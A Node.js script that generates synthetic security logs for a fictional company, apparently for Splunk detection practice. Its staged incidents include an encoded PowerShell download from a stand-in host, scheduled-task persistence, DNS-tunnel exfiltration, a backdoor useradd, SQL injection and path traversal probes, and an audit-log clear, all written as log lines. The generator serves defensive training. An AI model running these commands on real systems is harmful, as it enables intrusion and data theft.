// Writes one day of synthetic logs for "Kestrel Logistics", a made-up company, into data/.
// Default: a fixed day (14 Dec 2026, UTC), so tests and the practice site never change.
// --now: the same day shifted to end now, written to data/live/, so the Splunk dashboard's "last 24 hours" view has data.
import { mkdirSync, writeFileSync } from 'node:fs';
const root = new URL('..', import.meta.url), now = process.argv.includes('--now');
const DAY = Date.UTC(2026, 11, 14) / 1000;
const shift = now ? Math.floor(Date.now() / 1000) - (DAY + 86400) : 0;
let seed = 20261214;
const rnd = () => { seed = (seed + 0x6d2b79f5) | 0; let t = Math.imul(seed ^ (seed >>> 15), 1 | seed); t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t; return ((t ^ (t >>> 14)) >>> 0) / 2 ** 32; };
const int = (a, b) => a + Math.floor(rnd() * (b - a + 1)), pick = a => a[int(0, a.length - 1)];
const at = (h, m = 0, s = 0) => DAY + h * 3600 + m * 60 + s;
const work = () => at(int(8, 17), int(0, 59), int(0, 59)), any = () => DAY + int(0, 86399);
const iso = t => new Date((t + shift) * 1000).toISOString().replace('.000', '');
const MON = 'Jan Feb Mar Apr May Jun Jul Aug Sep Oct Nov Dec'.split(' ');
const syslog = t => { const d = new Date((t + shift) * 1000); return `${MON[d.getUTCMonth()]} ${String(d.getUTCDate()).padStart(2)} ${d.toISOString().slice(11, 19)}`; };
const apache = t => { const d = new Date((t + shift) * 1000); return `${String(d.getUTCDate()).padStart(2, '0')}/${MON[d.getUTCMonth()]}/${d.getUTCFullYear()}:${d.toISOString().slice(11, 19)} +0000`; };

const out = { linux_secure: [], access: [], winsec: [], sysmon: [], firewall: [], dns: [] };
const json = (file, t, o) => out[file].push([t, JSON.stringify({ time: iso(t), ...o })]);
const auth = (t, host, line) => out.linux_secure.push([t, `${syslog(t)} ${host} ${line}`]);
const web = (t, ip, method, uri, status, bytes, ua) => out.access.push([t, `${ip} - - [${apache(t)}] "${method} ${uri} HTTP/1.1" ${status} ${bytes} "-" "${ua}"`]);
const win = (t, Computer, EventCode, o) => json('winsec', t, { Computer, EventCode, ...o });
const proc = (t, Computer, User, ParentImage, Image, CommandLine) => json('sysmon', t, { Computer, EventCode: 1, User, ParentImage, Image, CommandLine });
const fw = (t, src_ip, dest_ip, dest_port, action, bytes_out, protocol = 'tcp') => json('firewall', t, { src_ip, dest_ip, dest_port, protocol, action, bytes_out });
const dns = (t, src_ip, query, record_type, answer) => json('dns', t, { src_ip, query, record_type, answer });

const staff = [['m.osei', 'FIN-WS07', '10.10.10.27'], ['l.varga', 'HR-WS03', '10.10.10.33'], ['r.banerjee', 'IT-WS01', '10.10.10.12'], ['t.nowak', 'OPS-WS04', '10.10.10.41'], ['a.silva', 'OPS-WS05', '10.10.10.42'], ['j.kim', 'FIN-WS08', '10.10.10.28']];
const UA = ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/143.0', 'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7) Safari/605.1.15', 'Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) Safari/604.1'];
const b64 = s => Buffer.from(s, 'utf16le').toString('base64');
const PS = 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe';

// ---------- ordinary activity ----------
for (let h = 0; h < 24; h++) for (const m of [0, 30]) auth(at(h, m, 1), 'web01', `CRON[${int(9000, 9999)}]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)`);
for (let i = 0; i < 14; i++) auth(work(), pick(['web01', 'app02']), `sshd[${int(2000, 9000)}]: Accepted publickey for ${pick(['r.banerjee', 'deploy'])} from 10.10.10.12 port ${int(49152, 65000)} ssh2: ED25519 SHA256:k3s${int(1000, 9999)}`);
for (let i = 0; i < 3; i++) auth(at(9, 12, i * 9), 'app02', `sshd[4410]: Failed password for r.banerjee from 10.10.10.12 port 50122 ssh2`);
auth(at(9, 12, 40), 'app02', 'sshd[4410]: Accepted password for r.banerjee from 10.10.10.12 port 50122 ssh2');
for (const [user, host, ip] of staff) {
  win(at(int(7, 8), int(0, 59), int(0, 59)), host, 4624, { TargetUserName: user, IpAddress: ip, LogonType: 2 });
  for (let i = 0; i < 12; i++) win(work(), pick(['DC01', 'FS01']), 4624, { TargetUserName: user, IpAddress: ip, LogonType: 3 });
  for (let i = 0; i < int(0, 3); i++) win(work(), 'DC01', 4625, { TargetUserName: user, IpAddress: ip, LogonType: 2, SubStatus: '0xC000006A' });
  for (let i = 0; i < 9; i++) {
    const [p, c] = pick([['C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE', '"EXCEL.EXE" /dde'], ['C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', '"chrome.exe" --type=renderer'], ['C:\\Windows\\System32\\notepad.exe', 'notepad.exe notes.txt'], ['C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE', '"OUTLOOK.EXE"']]);
    proc(work(), host, `KESTREL\\${user}`, 'C:\\Windows\\explorer.exe', p, c);
  }
  for (let i = 0; i < 55; i++) { const t = work(); dns(t, ip, pick(['www.office.example', 'mail.kestrel.example', 'maps.example', 'news.example', 'cdn.shopfront.example', 'login.office.example', 'files.kestrel.example']), 'A', `192.0.2.${int(10, 90)}`); fw(t + 1, ip, `192.0.2.${int(10, 90)}`, pick([443, 443, 443, 80]), 'allowed', int(900, 90000)); }
}
for (let i = 0; i < 330; i++) web(any(), `192.0.2.${int(100, 250)}`, pick(['GET', 'GET', 'GET', 'POST']), pick(['/', '/track', '/track?ref=KL' + int(10000, 99999), '/contact', '/static/app.css', '/static/logo.svg', '/quote']), pick([200, 200, 200, 200, 304, 404]), int(300, 24000), pick(UA));

// ---------- 01:00 approved vulnerability scan ----------
for (let p = 0; p < 64; p++) fw(at(1, 0, 5 + p * 2), '10.10.20.50', '10.10.20.8', [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445][p] ?? 1000 + p * 31, p % 9 ? 'blocked' : 'allowed', 60);
// ---------- 01:32 backup service account still using its old password ----------
for (let i = 0; i < 30; i++) win(at(1, 32, 0) + i * 5, 'FS01', 4625, { TargetUserName: 'svc_backup', IpAddress: '10.10.20.30', LogonType: 3, SubStatus: '0xC000006A' });
// ---------- 02:11 SSH guessing on web01 that succeeds ----------
for (let i = 0; i < 160; i++) auth(at(2, 10, 3) + Math.floor(i * 1.6), 'web01', `sshd[${2200 + i}]: Failed password for ${i % 4 ? 'deploy' : 'invalid user ' + pick(['admin', 'test', 'oracle', 'ubuntu'])} from 203.0.113.45 port ${40000 + i} ssh2`);
for (let i = 0; i < 6; i++) fw(at(2, 10, 2) + i * 45, '203.0.113.45', '10.10.20.11', 22, 'allowed', 4200);
auth(at(2, 14, 31), 'web01', 'sshd[2371]: Accepted password for deploy from 203.0.113.45 port 40177 ssh2');
auth(at(2, 16, 9), 'web01', 'sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/sbin/useradd -m -G sudo sysupdate');
auth(at(2, 16, 9), 'web01', 'useradd[2402]: new user: name=sysupdate, UID=1004, GID=1004, home=/home/sysupdate, shell=/bin/bash');
auth(at(2, 18, 40), 'web01', 'sshd[2410]: Accepted password for sysupdate from 203.0.113.45 port 40211 ssh2');
// ---------- 03:05 nightly off-site backup ----------
for (let i = 0; i < 40; i++) fw(at(3, 5, 0) + i * 60, '10.10.20.30', '203.0.113.200', 443, 'allowed', 104857600 + int(0, 9e6));
// ---------- 04:05 SSH guessing that gets nowhere ----------
for (let i = 0; i < 62; i++) auth(at(4, 5, 4) + i * 4, 'web01', `sshd[${3100 + i}]: Failed password for invalid user ${pick(['admin', 'pi', 'guest', 'postgres', 'ftpuser', 'support'])} from 198.51.100.77 port ${33000 + i} ssh2`);
// ---------- 05:20 web probing, all refused ----------
for (let i = 0; i < 48; i++) web(at(5, 20, 0) + i * 5, '198.51.100.23', 'GET', pick(['/index.php?id=1%27%20OR%201=1--', '/../../../../etc/passwd', '/wp-login.php', '/.env', '/admin/config.php', '/track?ref=1%20UNION%20SELECT%201', '/phpmyadmin/']), pick([404, 404, 403, 400]), int(150, 400), 'Mozilla/5.0 (compatible; probe/1.4)');
// ---------- 08:30 endpoint management runs an encoded inventory script ----------
['IT-WS01', 'FIN-WS08', 'OPS-WS04'].forEach((h, i) => proc(at(8, 30, 10 + i * 20), h, 'NT AUTHORITY\\SYSTEM', 'C:\\Program Files\\EndpointMgr\\agent.exe', PS, `powershell.exe -NoProfile -EncodedCommand ${b64('Get-HotFix | Export-Csv C:\\ProgramData\\EndpointMgr\\patches.csv')}`));
// ---------- 09:42 onwards: phishing on FIN-WS07 ----------
const fin = 'FIN-WS07', osei = 'KESTREL\\m.osei', office = 'C:\\Program Files\\Microsoft Office\\root\\Office16\\';
proc(at(9, 41, 12), fin, osei, office + 'OUTLOOK.EXE', office + 'WINWORD.EXE', '"WINWORD.EXE" /n "C:\\Users\\m.osei\\Downloads\\Invoice_88213.docm"');
proc(at(9, 42, 3), fin, osei, office + 'WINWORD.EXE', PS, `powershell.exe -w hidden -enc ${b64('Invoke-WebRequest http://invoice-portal.example/u.txt -OutFile $env:TEMP\\updater.exe')}`);
dns(at(9, 42, 4), '10.10.10.27', 'invoice-portal.example', 'A', '198.51.100.140');
fw(at(9, 42, 5), '10.10.10.27', '198.51.100.140', 80, 'allowed', 1200);
proc(at(9, 43, 20), fin, osei, PS, 'C:\\Windows\\System32\\schtasks.exe', 'schtasks.exe /create /tn "OneDrive Sync Helper" /tr C:\\Users\\m.osei\\AppData\\Local\\Temp\\updater.exe /sc minute /mo 15');
for (let i = 0; i < 130; i++) dns(at(10, 20, 2) + i * 4, '10.10.10.27', `${Array.from({ length: 52 }, () => pick([...'abcdefghijklmnopqrstuvwxyz234567'])).join('')}.t.telemetry-sync.example`, 'TXT', 'ok');
for (let i = 0; i < 45; i++) fw(at(11, 5, 0) + i * 62, '10.10.10.27', '198.51.100.140', 443, 'allowed', 15e6 + int(0, 2e6));
win(at(12, 10, 44), fin, 1102, { SubjectUserName: 'm.osei', Message: 'The audit log was cleared.' });
// ---------- 13:02 password spray that finds one weak password ----------
['a.silva', 'b.rossi', 'c.dubois', 'd.haas', 'e.lind', 'f.moreau', 'g.patel', 'h.sato', 'i.costa', 'j.kim', 'k.brandt', 'l.varga', 'm.osei', 'n.ali', 'o.berg', 'p.wright', 'q.li', 'r.banerjee', 's.jensen', 'u.adeyemi', 'v.petrov', 'w.scott'].forEach((u, i) => win(at(13, 2, 0) + i * 41, 'DC01', 4625, { TargetUserName: u, IpAddress: '203.0.113.90', LogonType: 3, SubStatus: '0xC000006A' }));
win(at(13, 17, 30), 'DC01', 4624, { TargetUserName: 't.nowak', IpAddress: '203.0.113.90', LogonType: 3 });
// ---------- 14:32 port scan from an HR workstation ----------
proc(at(14, 31, 40), 'HR-WS03', 'KESTREL\\l.varga', 'C:\\Windows\\explorer.exe', 'C:\\Users\\l.varga\\Downloads\\netscan-portable.exe', 'netscan-portable.exe 10.10.20.0/24');
for (let p = 0; p < 90; p++) fw(at(14, 32, 0) + p, '10.10.10.33', p % 2 ? '10.10.20.8' : '10.10.20.5', [22, 23, 80, 135, 139, 389, 443, 445, 1433, 3306, 3389, 5900][Math.floor(p / 2)] ?? 6000 + p * 17, p % 11 ? 'blocked' : 'allowed', 60);
// ---------- 15:10 planned admin group change ----------
win(at(15, 10, 22), 'FS01', 4732, { SubjectUserName: 'r.banerjee', TargetUserName: 'Administrators', MemberName: 'svc_patch' });

const names = { linux_secure: 'linux_secure.log', access: 'access.log', winsec: 'winsec.json', sysmon: 'sysmon.json', firewall: 'firewall.json', dns: 'dns.json' };
const dir = new URL(now ? 'data/live/' : 'data/sample/', root); mkdirSync(dir, { recursive: true });
let total = 0;
for (const [k, rows] of Object.entries(out)) { rows.sort((a, b) => a[0] - b[0]); total += rows.length; writeFileSync(new URL(names[k], dir), rows.map(r => r[1]).join('\n') + '\n'); }
console.log(`${total} events written to ${now ? 'data/live' : 'data/sample'}`);
